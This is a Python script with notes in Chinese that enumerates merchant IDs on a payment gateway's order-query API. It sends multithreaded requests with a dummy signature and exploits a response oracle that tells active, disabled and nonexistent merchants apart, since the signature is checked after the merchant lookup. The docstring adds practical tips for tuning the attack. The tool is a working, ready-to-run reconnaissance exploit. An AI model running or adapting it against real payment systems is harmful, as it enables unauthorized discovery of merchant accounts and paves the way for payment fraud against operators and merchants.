#!/usr/bin/env python3
"""通用 mchId 存在性枚举器 —— 支付网关查单接口三态 oracle。

用法:
  python3 mchid_oracle_enum.py \
      --url https://pay.example.com/api/pay/query_order \
      --lo 1 --hi 20000 --threads 30 \
      --order-no CZ_TEST \
      --hit "Verify pay sign" --off "not available" --miss "Can't found"

判定:
  hit  → 商户号存在且启用（只差签名）
  off  → 存在但停用
  miss → 不存在
其余响应原样打印 —— 多数是参数名/编码不对，不是枚举失败，先修契约再跑。

要点（踩过的坑）:
- mchId / mchOrderNo / sign 全走 **query string 或 form**。塞 JSON body 服务端读不到，
  回的还是 `params[mchId] error`，看着像「没填」。
- sign 只要非空即可 —— 校验排在商户查询之后，不需要真密钥。
- 先传一次字母（如 GM00001）定字符集：回 params error = **格式错**，不是「不存在」。
  不先探字符集就直接枚举，会把字母空间当数字段白扫。
"""
import argparse
import concurrent.futures as cf
import json
import sys
import time

import requests

requests.packages.urllib3.disable_warnings()

UA = "Mozilla/5.0"


def probe(url, mid, order_no, hit, off, miss, timeout):
    params = {"mchId": mid, "mchOrderNo": order_no, "sign": "x"}
    try:
        r = requests.get(url, params=params, headers={"User-Agent": UA},
                         timeout=timeout, verify=False)
        txt = r.text[:400]
    except Exception as e:  # 网络错误不当作 miss
        return (mid, "ERR", repr(e)[:80])
    if hit in txt:
        return (mid, "ACTIVE", txt)
    if off in txt:
        return (mid, "DISABLED", txt)
    if miss in txt:
        return (mid, "NONE", "")
    return (mid, "OTHER", txt)


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--url", required=True)
    ap.add_argument("--lo", type=int, default=1)
    ap.add_argument("--hi", type=int, default=20000)
    ap.add_argument("--threads", type=int, default=30)
    ap.add_argument("--order-no", default="CZ_TEST")
    ap.add_argument("--hit", default="Verify pay sign")
    ap.add_argument("--off", default="not available")
    ap.add_argument("--miss", default="Can't found")
    ap.add_argument("--timeout", type=float, default=8.0)
    ap.add_argument("--out", default="mchids.jsonl")
    args = ap.parse_args()

    t0 = time.time()
    found, other = [], []
    fh = open(args.out, "w", encoding="utf-8")

    with cf.ThreadPoolExecutor(max_workers=args.threads) as ex:
        futs = {ex.submit(probe, args.url, str(m), args.order_no,
                          args.hit, args.off, args.miss, args.timeout): m
                for m in range(args.lo, args.hi + 1)}
        for i, f in enumerate(cf.as_completed(futs), 1):
            mid, st, txt = f.result()
            if st in ("ACTIVE", "DISABLED"):
                found.append((mid, st))
                fh.write(json.dumps({"mchId": mid, "state": st,
                                     "resp": txt}, ensure_ascii=False) + "\n")
                fh.flush()
                print(f"[{st}] {mid}  {txt[:110]}", flush=True)
            elif st == "OTHER":
                other.append((mid, txt))
                print(f"[OTHER] {mid}  {txt[:110]}", flush=True)
            if i % 2000 == 0:
                print(f"... {i} probed, {len(found)} found", file=sys.stderr, flush=True)

    fh.close()
    dt = time.time() - t0
    act = [m for m, s in found if s == "ACTIVE"]
    off = [m for m, s in found if s == "DISABLED"]
    print(f"\n=== {dt:.0f}s  扫描 {args.lo}-{args.hi} ===")
    print(f"ACTIVE  {len(act)}: {act}")
    print(f"DISABLED {len(off)}: {off}")
    if other:
        print(f"OTHER {len(other)} 条 —— 先看它们，多半是契约没对（参数名/编码），不是枚举失败")
        for m, t in other[:5]:
            print(f"  {m}: {t[:160]}")


if __name__ == "__main__":
    main()
